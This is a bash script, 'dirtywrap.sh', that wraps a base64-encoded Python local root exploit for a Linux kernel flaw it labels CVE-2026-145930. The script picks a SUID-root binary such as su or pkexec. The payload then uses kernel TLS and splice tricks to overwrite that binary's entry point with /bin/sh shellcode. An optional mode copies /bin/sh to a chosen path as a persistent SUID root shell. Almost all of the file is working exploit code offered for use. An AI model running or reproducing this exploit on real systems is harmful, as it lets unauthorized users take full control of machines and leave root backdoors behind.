#!/usr/bin/env bash
set -u

USAGE="usage: dirtywrap.sh [TARGET] [--suid <path>] [--check] [--dry-run] [--help]

  TARGET          SUID root binary to poison (default: auto-detect)
  --suid <path>   after root, install a SUID root shell at <path> and verify
  --check         detect only: is this host vulnerable to CVE-2026-145930 ?
  --dry-run       resolve target and print what would run, do not exploit
  -h, --help      this message"

TARGET_ARG=""
SUID_PATH=""
CHECK=0
DRY=0

while [ $# -gt 0 ]; do
  case "$1" in
    --suid)
      [ $# -ge 2 ] || { echo "SUID_MISSING: --suid needs a path" >&2; exit 2; }
      SUID_PATH="$2"; shift 2 ;;
    --suid=*) SUID_PATH="${1#*=}"; shift ;;
    --check)   CHECK=1; shift ;;
    --dry-run) DRY=1; shift ;;
    -h|--help) echo "$USAGE"; exit 0 ;;
    --*) echo "unknown option: $1" >&2; echo "$USAGE" >&2; exit 2 ;;
    *) TARGET_ARG="$1"; shift ;;
  esac
done

elf_ok() {
  [ -e "${1:-}" ] || return 1
  [ "$(head -c 4 "$1" 2>/dev/null | od -An -tx1 | tr -d ' \n')" = "7f454c46" ]
}

usable() {
  [ -n "${1:-}" ] || return 1
  [ -e "$1" ] || return 1
  [ -u "$1" ] || return 1
  [ "$(stat -c %u "$1" 2>/dev/null)" = "0" ] || return 1
  [ -x "$1" ] || return 1
  elf_ok "$1"
}

CANDS="/bin/su /usr/bin/su /usr/bin/chage /usr/bin/pkexec /usr/bin/passwd
/usr/bin/crontab /usr/bin/mount /usr/bin/umount /usr/bin/fusermount
/usr/bin/fusermount3 /usr/bin/quota /usr/bin/newgrp /usr/bin/gpasswd
/usr/bin/chfn /usr/bin/sudo /usr/sbin/exim /usr/sbin/userhelper
/usr/bin/mount.nfs /usr/sbin/pam_timestamp_check"

SCAN="/usr/bin /bin /usr/sbin /sbin /usr/local/bin /usr/local/sbin"

detect() {
  local c d n
  for c in $CANDS; do
    if usable "$c"; then printf '%s' "$c"; return 0; fi
  done
  for d in $SCAN; do
    [ -d "$d" ] || continue
    for n in $(ls "$d" 2>/dev/null); do
      if usable "$d/$n"; then printf '%s' "$d/$n"; return 0; fi
    done
  done
  return 1
}

check_vuln() {
  local k c t u
  k=$(uname -r)
  c=$(rpm -q --changelog kernel 2>/dev/null | grep -c CVE-2026-145930)
  t=$([ -f "/lib/modules/$k/kernel/net/tls/tls.ko.xz" ] && echo ADA || echo TIDAK)
  unshare -Urn /sbin/ip l a x type bond >/dev/null 2>&1
  u=$(python3 -c 'import socket;s=socket.socket();s.bind(("",0));s.connect(s.getsockname());s.setsockopt(socket.IPPROTO_TCP,31,b"tls");print("SIAP")' 2>/dev/null || echo GAGAL)
  echo "kernel=$k"
  echo "changelog_CVE=$c tls.ko=$t TCP_ULP=$u"
  if [ "$c" = 0 ] && [ "$t" = ADA ] && [ "$u" = SIAP ]; then
    echo "VERDICT=VULNERABLE"
  else
    echo "VERDICT=PATCHED-ATAU-TERTUTUP"
  fi
}

if [ "$CHECK" = 1 ]; then
  check_vuln
  exit 0
fi

if [ -n "$TARGET_ARG" ]; then
  TARGET="$TARGET_ARG"
  usable "$TARGET" || echo "TARGET_WARN $TARGET (suid/root/elf/exec not satisfied), using anyway" >&2
  MODE=EXPLICIT
else
  TARGET=$(detect) || { echo "TARGET_NONE: no executable SUID root binary found" >&2; exit 2; }
  MODE=AUTO-DETECT
fi

if [ "$DRY" = 1 ]; then
  echo "TARGET=$TARGET" >&2
  echo "MODE=$MODE" >&2
  [ -n "$SUID_PATH" ] && echo "SUID=$SUID_PATH" >&2
  echo "DRY_RUN=1 - no exploit executed" >&2
  exit 0
fi

command -v python3 >/dev/null 2>&1 || { echo "NEED_PYTHON3" >&2; exit 2; }
command -v unshare >/dev/null 2>&1 || echo "WARN unshare missing" >&2

WORK=$(mktemp 2>/dev/null || echo "/tmp/dw.$$.py")
sed -n '/^# ---BEGIN PAYLOAD---$/,/^# ---END PAYLOAD---$/p' "$0" | sed '1d;$d' | base64 -d > "$WORK" || {
  echo "EXTRACT_FAIL" >&2; rm -f "$WORK"; exit 2
}

ARGS=""
[ -n "$TARGET_ARG" ] && ARGS="$TARGET_ARG"
[ -n "$SUID_PATH" ] && ARGS="$ARGS --suid $SUID_PATH"

printf 'id\nwhoami\nexit\n' | timeout 300 python3 "$WORK" $ARGS
RC=$?
rm -f "$WORK"

if [ -n "$SUID_PATH" ]; then
  if [ -u "$SUID_PATH" ] && [ "$(stat -c %u "$SUID_PATH" 2>/dev/null)" = 0 ]; then
    echo "SUID_VERIFY_OK $SUID_PATH mode=$(stat -c %a "$SUID_PATH") id_u=$("$SUID_PATH" -p -c 'id -u' 2>/dev/null || echo '?')"
  else
    echo "SUID_VERIFY_FAIL $SUID_PATH"
  fi
fi

exit $RC

# ---BEGIN PAYLOAD---
IyEvdXNyL2Jpbi9lbnYgcHl0aG9uMwppbXBvcnQgb3MKaW1wb3J0IHN5cwppbXBvcnQgc29ja2V0CmltcG9ydCBzaGxleAppbXBvcnQgY3R5cGVzCmltcG9ydCB0aHJlYWRpbmcKClNPTF9UQ1AgPSA2ClRDUF9VTFAgPSAzMQpTT0xfVExTID0gMjgyClRMU19UWCA9IDEKTVNHX01PUkUgPSAweDgwMDAKTVNHX0RPTlRXQUlUID0gMHg0MApTUExJQ0VfRl9NT1JFID0gNAoKVExTX0NSWVBUT19JTkZPID0gYiJceDAzXHgwM1x4MzMiICsgYnl0ZXMoMzcpCgpQQVlMT0FEID0gYnl0ZXMuZnJvbWhleCgKICAgICIzMWZmIgogICAgIjZhNjkiICI1OCIKICAgICIwZjA1IgogICAgIjMxZDIiCiAgICAiNTIiCiAgICAiNDhiODJmNjI2OTZlMmY3MzY4MDAiCiAgICAiNTAiCiAgICAiNDg4OWU3IgogICAgIjUyIgogICAgIjU3IgogICAgIjQ4ODllNiIKICAgICI2YTNiIiAiNTgiCiAgICAiMGYwNSIKKQoKQ0FORElEQVRFUyA9IFsKICAgICIvYmluL3N1IiwgIi91c3IvYmluL3N1IiwKICAgICIvdXNyL2Jpbi9jaGFnZSIsICIvdXNyL2Jpbi9wa2V4ZWMiLCAiL3Vzci9iaW4vcGFzc3dkIiwKICAgICIvdXNyL2Jpbi9jcm9udGFiIiwgIi91c3IvYmluL21vdW50IiwgIi91c3IvYmluL3Vtb3VudCIsCiAgICAiL3Vzci9iaW4vZnVzZXJtb3VudCIsICIvdXNyL2Jpbi9mdXNlcm1vdW50MyIsICIvdXNyL2Jpbi9xdW90YSIsCiAgICAiL3Vzci9iaW4vbmV3Z3JwIiwgIi91c3IvYmluL2dwYXNzd2QiLCAiL3Vzci9iaW4vY2hmbiIsCiAgICAiL3Vzci9iaW4vc3VkbyIsICIvdXNyL3NiaW4vZXhpbSIsICIvdXNyL3NiaW4vdXNlcmhlbHBlciIsCiAgICAiL3Vzci9iaW4vbW91bnQubmZzIiwgIi91c3Ivc2Jpbi9wYW1fdGltZXN0YW1wX2NoZWNrIiwKXQoKU0NBTl9ESVJTID0gWyIvdXNyL2JpbiIsICIvYmluIiwgIi91c3Ivc2JpbiIsICIvc2JpbiIsICIvdXNyL2xvY2FsL2JpbiIsICIvdXNyL2xvY2FsL3NiaW4iXQoKVVNBR0UgPSAidXNhZ2U6IGRpcnR5d3JhcC5weSBbVEFSR0VUXSBbLS1zdWlkIDxwYXRoPl1cbiIKCgpkZWYgZWxmX29rKHBhdGgpOgogICAgdHJ5OgogICAgICAgIHdpdGggb3BlbihwYXRoLCAicmIiKSBhcyBmOgogICAgICAgICAgICByZXR1cm4gZi5yZWFkKDQpID09IGIiXHg3ZkVMRiIKICAgIGV4Y2VwdCBPU0Vycm9yOgogICAgICAgIHJldHVybiBGYWxzZQoKCmRlZiBzdGF0X2lzX3N1aWQobW9kZSk6CiAgICByZXR1cm4gYm9vbChtb2RlICYgMG80MDAwKQoKCmRlZiB1c2FibGUocGF0aCk6CiAgICBpZiBub3QgcGF0aDoKICAgICAgICByZXR1cm4gRmFsc2UKICAgIHRyeToKICAgICAgICBzdCA9IG9zLnN0YXQocGF0aCkKICAgIGV4Y2VwdCBPU0Vycm9yOgogICAgICAgIHJldHVybiBGYWxzZQogICAgaWYgbm90IHN0YXRfaXNfc3VpZChzdC5zdF9tb2RlKToKICAgICAgICByZXR1cm4gRmFsc2UKICAgIGlmIHN0LnN0X3VpZCAhPSAwOgogICAgICAgIHJldHVybiBGYWxzZQogICAgaWYgbm90IG9zLmFjY2VzcyhwYXRoLCBvcy5YX09LKToKICAgICAgICByZXR1cm4gRmFsc2UKICAgIHJldHVybiBlbGZfb2socGF0aCkKCgpkZWYgZGV0ZWN0KCk6CiAgICBmb3IgYyBpbiBDQU5ESURBVEVTOgogICAgICAgIGlmIHVzYWJsZShjKToKICAgICAgICAgICAgcmV0dXJuIGMKICAgIGZvciBkIGluIFNDQU5fRElSUzoKICAgICAgICB0cnk6CiAgICAgICAgICAgIG5hbWVzID0gc29ydGVkKG9zLmxpc3RkaXIoZCkpCiAgICAgICAgZXhjZXB0IE9TRXJyb3I6CiAgICAgICAgICAgIGNvbnRpbnVlCiAgICAgICAgZm9yIG4gaW4gbmFtZXM6CiAgICAgICAgICAgIHAgPSBvcy5wYXRoLmpvaW4oZCwgbikKICAgICAgICAgICAgaWYgdXNhYmxlKHApOgogICAgICAgICAgICAgICAgcmV0dXJuIHAKICAgIHJldHVybiBOb25lCgoKZGVmIHBhcnNlX2FyZ3MoKToKICAgIHRhcmdldCA9IE5vbmUKICAgIHN1aWQgPSBOb25lCiAgICBpID0gMQogICAgd2hpbGUgaSA8IGxlbihzeXMuYXJndik6CiAgICAgICAgYSA9IHN5cy5hcmd2W2ldCiAgICAgICAgaWYgYSA9PSAiLS1zdWlkIjoKICAgICAgICAgICAgaWYgaSArIDEgPj0gbGVuKHN5cy5hcmd2KToKICAgICAgICAgICAgICAgIHN5cy5zdGRlcnIud3JpdGUoIlNVSURfTUlTU0lORzogLS1zdWlkIG5lZWRzIGEgcGF0aFxuIikKICAgICAgICAgICAgICAgIHN5cy5leGl0KDIpCiAgICAgICAgICAgIHN1aWQgPSBzeXMuYXJndltpICsgMV0KICAgICAgICAgICAgaSArPSAyCiAgICAgICAgZWxpZiBhLnN0YXJ0c3dpdGgoIi0tc3VpZD0iKToKICAgICAgICAgICAgc3VpZCA9IGEuc3BsaXQoIj0iLCAxKVsxXQogICAgICAgICAgICBpICs9IDEKICAgICAgICBlbGlmIGEgaW4gKCItaCIsICItLWhlbHAiKToKICAgICAgICAgICAgc3lzLnN0ZGVyci53cml0ZShVU0FHRSkKICAgICAgICAgICAgc3lzLmV4aXQoMCkKICAgICAgICBlbHNlOgogICAgICAgICAgICB0YXJnZXQgPSBhCiAgICAgICAgICAgIGkgKz0gMQogICAgcmV0dXJuIHRhcmdldCwgc3VpZAoKCmRlZiByZXNvbHZlKHRhcmdldF9hcmcpOgogICAgaWYgdGFyZ2V0X2FyZzoKICAgICAgICBpZiBub3QgdXNhYmxlKHRhcmdldF9hcmcpOgogICAgICAgICAgICBzeXMuc3RkZXJyLndyaXRlKCJUQVJHRVRfV0FSTiAlcyAoc3VpZC9yb290L2VsZi9leGVjIG5vdCBzYXRpc2ZpZWQpLCB1c2luZyBhbnl3YXlcbiIgJSB0YXJnZXRfYXJnKQogICAgICAgIHJldHVybiB0YXJnZXRfYXJnCiAgICB0ID0gZGV0ZWN0KCkKICAgIGlmIG5vdCB0OgogICAgICAgIHN5cy5zdGRlcnIud3JpdGUoIlRBUkdFVF9OT05FOiBubyBleGVjdXRhYmxlIFNVSUQgcm9vdCBiaW5hcnkgZm91bmRcbiIpCiAgICAgICAgc3lzLmV4aXQoMikKICAgIHJldHVybiB0CgoKZGVmIHN1aWRfc2NyaXB0KHBhdGgpOgogICAgcSA9IHNobGV4LnF1b3RlKHBhdGgpCiAgICBkID0gc2hsZXgucXVvdGUob3MucGF0aC5kaXJuYW1lKHBhdGgpIG9yICIuIikKICAgIHJldHVybiAiOyAiLmpvaW4oWwogICAgICAgICdGPSQoYXdrIFwnJDI9PSIvdG1wIntwcmludCAkMX1cJyAvZXRjL2ZzdGFiKScsCiAgICAgICAgJ1sgLW4gIiRGIiBdICYmIG1vdW50IC1vIHJlbW91bnQsZXhlYyxzdWlkICIkRiIgL3RtcCAyPi9kZXYvbnVsbCB8fCBtb3VudCAtbyByZW1vdW50LGV4ZWMsc3VpZCAvdG1wIDI+L2Rldi9udWxsIHx8IHRydWUnLAogICAgICAgICJta2RpciAtcCAiICsgZCwKICAgICAgICAicm0gLWYgIiArIHEsCiAgICAgICAgImNwIC9iaW4vc2ggIiArIHEsCiAgICAgICAgImNob3duIHJvb3Q6cm9vdCAiICsgcSwKICAgICAgICAiY2htb2QgNDc1NSAiICsgcSwKICAgICAgICAibHMgLWxhICIgKyBxLAogICAgICAgIHEgKyAiIC1wIC1jIFwiaWQgLXVcIiIsCiAgICAgICAgImVjaG8gU1VJRF9ET05FIiwKICAgICAgICAiZXhpdCIsCiAgICBdKSArICJcbiIKCgpkZWYgcnVuX2FzX3Jvb3Qoc2NyaXB0KToKICAgIHIsIHcgPSBvcy5waXBlKCkKICAgIG9zLndyaXRlKHcsIHNjcmlwdC5lbmNvZGUoKSkKICAgIG9zLmNsb3NlKHcpCiAgICBwaWQgPSBvcy5mb3JrKCkKICAgIGlmIHBpZCA9PSAwOgogICAgICAgIG9zLmR1cDIociwgMCkKICAgICAgICBvcy5jbG9zZShyKQogICAgICAgIG9zLmV4ZWNsKFRBUkdFVCwgVEFSR0VUKQogICAgb3MuY2xvc2UocikKICAgIF8sIHN0ID0gb3Mud2FpdHBpZChwaWQsIDApCiAgICByZXR1cm4gc3QKCgpkZWYgdmVyaWZ5X3N1aWQocGF0aCk6CiAgICB0cnk6CiAgICAgICAgc3QgPSBvcy5zdGF0KHBhdGgpCiAgICBleGNlcHQgT1NFcnJvciBhcyBlOgogICAgICAgIHJldHVybiAiU1VJRF9GQUlMIHN0YXQ9JXMiICUgZQogICAgbW9kZSA9IHN0LnN0X21vZGUgJiAwbzc3NzcKICAgIGlmIG5vdCBzdGF0X2lzX3N1aWQoc3Quc3RfbW9kZSkgb3Igc3Quc3RfdWlkICE9IDA6CiAgICAgICAgcmV0dXJuICJTVUlEX0ZBSUwgbW9kZT0lbyB1aWQ9JWQiICUgKG1vZGUsIHN0LnN0X3VpZCkKICAgIG91dCA9IG9zLnBvcGVuKHNobGV4LnF1b3RlKHBhdGgpICsgIiAtcCAtYyAnaWQgLXUnIDI+JjEiKS5yZWFkKCkuc3RyaXAoKQogICAgcmV0dXJuICJTVUlEX09LIG1vZGU9JW8gdWlkPSVkIHNpemU9JWQgaWRfdT0lcyIgJSAobW9kZSwgc3Quc3RfdWlkLCBzdC5zdF9zaXplLCBvdXQgb3IgIj8iKQoKClRBUkdFVF9BUkcsIFNVSURfUEFUSCA9IHBhcnNlX2FyZ3MoKQpUQVJHRVQgPSByZXNvbHZlKFRBUkdFVF9BUkcpCnN5cy5zdGRlcnIud3JpdGUoIlRBUkdFVD0lc1xuIiAlIFRBUkdFVCkKc3lzLnN0ZGVyci53cml0ZSgiTU9ERT0lc1xuIiAlICgiQVVUTy1ERVRFQ1QiIGlmIG5vdCBUQVJHRVRfQVJHIGVsc2UgIkVYUExJQ0lUIikpCmlmIFNVSURfUEFUSDoKICAgIHN5cy5zdGRlcnIud3JpdGUoIlNVSUQ9JXNcbiIgJSBTVUlEX1BBVEgpCnN5cy5zdGRlcnIuZmx1c2goKQoKc3lzLnNldHN3aXRjaGludGVydmFsKDFlLTYpCgpsaWJjID0gY3R5cGVzLkNETEwoTm9uZSkKc3BsaWNlID0gbGliYy5zcGxpY2UKdm1zcGxpY2UgPSBsaWJjLnZtc3BsaWNlCgp0YXJnZXQgPSBvcy5vcGVuKFRBUkdFVCwgb3MuT19SRE9OTFkpCmVudHJ5X29mZiA9IGludC5mcm9tX2J5dGVzKG9zLnByZWFkKHRhcmdldCwgOCwgMjQpLCAibGl0dGxlIikKc3lzLnN0ZGVyci53cml0ZSgiZW50cnlfb2ZmPSVkXG4iICUgZW50cnlfb2ZmKQpzeXMuc3RkZXJyLmZsdXNoKCkKCnNvY2sgPSBzb2NrZXQuc29ja2V0KCkKc29jay5iaW5kKCgiIiwgMCkpCnNvY2suY29ubmVjdChzb2NrLmdldHNvY2tuYW1lKCkpCnNvY2tfZmQgPSBzb2NrLmZpbGVubygpCgpmb3IgY21kIGluICgidW5zaGFyZSAtVXJuIC9zYmluL2lwIGwgYSB4IHR5cGUgYm9uZCAyPi9kZXYvbnVsbCIsCiAgICAgICAgICAgICJ1bnNoYXJlIC1Vcm4gL3Vzci9zYmluL2lwIGwgYSB4IHR5cGUgYm9uZCAyPi9kZXYvbnVsbCIsCiAgICAgICAgICAgICJ1bnNoYXJlIC1Vcm4gaXAgbCBhIHggdHlwZSBib25kIDI+L2Rldi9udWxsIik6CiAgICBpZiBvcy5zeXN0ZW0oY21kKSA9PSAwOgogICAgICAgIGJyZWFrCgp0cnk6CiAgICBzb2NrLnNldHNvY2tvcHQoU09MX1RDUCwgVENQX1VMUCwgYiJ0bHMiKQogICAgc29jay5zZXRzb2Nrb3B0KFNPTF9UTFMsIFRMU19UWCwgVExTX0NSWVBUT19JTkZPKQpleGNlcHQgT1NFcnJvciBhcyBlOgogICAgc3lzLnN0ZGVyci53cml0ZSgiS1RMU19GQUlMIGVycm5vPSVzXG4iICUgZ2V0YXR0cihlLCAiZXJybm8iLCAiPyIpKQogICAgc3lzLnN0ZGVyci5mbHVzaCgpCiAgICBzeXMuZXhpdCgzKQoKc3lzLnN0ZGVyci53cml0ZSgiS1RMU19PS1xuIikKc3lzLnN0ZGVyci5mbHVzaCgpCgpwaXBlX3IsIHBpcGVfdyA9IG9zLnBpcGUoKQpzcF9hLCBzcF9iID0gc29ja2V0LnNvY2tldHBhaXIoKQpzcF9iX2ZkID0gc3BfYi5maWxlbm8oKQoKZ2FkZ2V0X2J1ZiA9IGN0eXBlcy5jcmVhdGVfc3RyaW5nX2J1ZmZlcig0MDk2KQpnYWRnZXRfaW92ID0gKGN0eXBlcy5jX3ZvaWRfcCAqIDIpKGN0eXBlcy5hZGRyZXNzb2YoZ2FkZ2V0X2J1ZiksIDEpCgpzdGVwID0gWzBdCnBheWxvYWRfYm94ID0gW2IiXHg5MCJdCgoKZGVmIHJhY2Vfc2VuZGVyKCk6CiAgICB3aGlsZSBUcnVlOgogICAgICAgIGlmIHN0ZXBbMF0gPT0gMToKICAgICAgICAgICAgc29jay5zZW5kKHBheWxvYWRfYm94WzBdWzoxXSwgTVNHX01PUkUpCiAgICAgICAgICAgIHN0ZXBbMF0gPSAyCiAgICAgICAgZWxpZiBzdGVwWzBdID09IDM6CiAgICAgICAgICAgIHNvY2suc2VuZChwYXlsb2FkX2JveFswXSwgTVNHX01PUkUpCiAgICAgICAgICAgIHN0ZXBbMF0gPSA0CgoKdGhyZWFkaW5nLlRocmVhZCh0YXJnZXQ9cmFjZV9zZW5kZXIsIGRhZW1vbj1UcnVlKS5zdGFydCgpCgoKZGVmIGZpcnN0X3dyb25nX2J5dGUoKToKICAgIGN1ciA9IG9zLnByZWFkKHRhcmdldCwgbGVuKFBBWUxPQUQpLCBlbnRyeV9vZmYpCiAgICByZXR1cm4gbmV4dCgoaSBmb3IgaSBpbiByYW5nZShsZW4oUEFZTE9BRCkpIGlmIGN1cltpXSAhPSBQQVlMT0FEW2ldKSwgLTEpCgoKZGV0ZXJtaW5pc3RpYyA9IFRydWUKcG9zID0gZmlyc3Rfd3JvbmdfYnl0ZSgpCnBhc3NlcyA9IDAKd2hpbGUgcG9zID49IDA6CiAgICBwYXNzZXMgKz0gMQogICAgaWYgcGFzc2VzICUgMjAgPT0gMDoKICAgICAgICBzeXMuc3RkZXJyLndyaXRlKCJwYXNzPSVkIHBvcz0lZCByb3V0ZT0lc1xuIiAlIChwYXNzZXMsIHBvcywgImRldCIgaWYgZGV0ZXJtaW5pc3RpYyBlbHNlICJyYWNlIikpCiAgICAgICAgc3lzLnN0ZGVyci5mbHVzaCgpCiAgICBuID0gbWluKGxlbihQQVlMT0FEKSAtIHBvcywgNDA5NiAtIChlbnRyeV9vZmYgKyBwb3MpICUgNDA5NikKICAgIGlmIGRldGVybWluaXN0aWM6CiAgICAgICAgb3MubHNlZWsodGFyZ2V0LCBlbnRyeV9vZmYgKyBwb3MsIDApCiAgICAgICAgc3BsaWNlKHRhcmdldCwgMCwgcGlwZV93LCAwLCBuLCAwKQogICAgICAgIHNwbGljZShwaXBlX3IsIDAsIHNvY2tfZmQsIDAsIG4sIFNQTElDRV9GX01PUkUpCiAgICAgICAgc3BfYS5zZW5kKDE2ICogYiJDIikKICAgICAgICBzcGxpY2Uoc3BfYl9mZCwgMCwgcGlwZV93LCAwLCAxNiwgMCkKICAgICAgICBzcGxpY2UocGlwZV9yLCAwLCBzb2NrX2ZkLCAwLCAxNiwgU1BMSUNFX0ZfTU9SRSkKICAgICAgICBzb2NrLnNlbmQoUEFZTE9BRFtwb3M6cG9zICsgbl0sIE1TR19NT1JFKQogICAgZWxzZToKICAgICAgICBuID0gbWluKG4sIDE1KQogICAgICAgIGZpbGxlciA9IDE2IC0gbgogICAgICAgIHBheWxvYWRfYm94WzBdID0gYiJceDkwIiArIFBBWUxPQURbcG9zOnBvcyArIG5dCiAgICAgICAgc3RlcFswXSA9IDEKICAgICAgICB3aGlsZSBzdGVwWzBdICE9IDI6CiAgICAgICAgICAgIHBhc3MKICAgICAgICBzcF9hLnNlbmQoZmlsbGVyICogYiJDIikKICAgICAgICBvcy5sc2Vlayh0YXJnZXQsIGVudHJ5X29mZiArIHBvcywgMCkKICAgICAgICBzcGxpY2UodGFyZ2V0LCAwLCBwaXBlX3csIDAsIG4sIDApCiAgICAgICAgc3BsaWNlKHNwX2JfZmQsIDAsIHBpcGVfdywgMCwgZmlsbGVyLCAwKQogICAgICAgIHZtc3BsaWNlKHBpcGVfdywgZ2FkZ2V0X2lvdiwgMSwgMCkKICAgICAgICBzdGVwWzBdID0gMwogICAgICAgIHNwbGljZShwaXBlX3IsIDAsIHNvY2tfZmQsIDAsIG4gKyBmaWxsZXIgKyAxLCAwKQogICAgICAgIHdoaWxlIHN0ZXBbMF0gIT0gNDoKICAgICAgICAgICAgcGFzcwogICAgICAgIHN0ZXBbMF0gPSAwCiAgICBzb2NrLnNlbmQoYiJaIikKICAgIHRyeToKICAgICAgICBzb2NrLnJlY3YoMSA8PCAyMCwgTVNHX0RPTlRXQUlUKQogICAgZXhjZXB0IE9TRXJyb3I6CiAgICAgICAgcGFzcwogICAgbnh0ID0gZmlyc3Rfd3JvbmdfYnl0ZSgpCiAgICBpZiBkZXRlcm1pbmlzdGljIGFuZCBueHQgPT0gcG9zOgogICAgICAgIGRldGVybWluaXN0aWMgPSBGYWxzZQogICAgcG9zID0gbnh0CgpzeXMuc3RkZXJyLndyaXRlKCJPVkVSV1JJVEVfRE9ORSBwYXNzZXM9JWRcbiIgJSBwYXNzZXMpCnN5cy5zdGRlcnIuZmx1c2goKQoKaWYgU1VJRF9QQVRIOgogICAgc3QgPSBydW5fYXNfcm9vdChzdWlkX3NjcmlwdChTVUlEX1BBVEgpKQogICAgc3lzLnN0ZGVyci53cml0ZSgiUk9PVF9FWEVDIHN0YXR1cz0lZFxuIiAlIHN0KQogICAgc3lzLnN0ZGVyci53cml0ZSh2ZXJpZnlfc3VpZChTVUlEX1BBVEgpICsgIlxuIikKICAgIHN5cy5zdGRlcnIuZmx1c2goKQogICAgc3lzLmV4aXQoMCkKCm9zLmV4ZWNsKFRBUkdFVCwgVEFSR0VUKQo=
# ---END PAYLOAD---
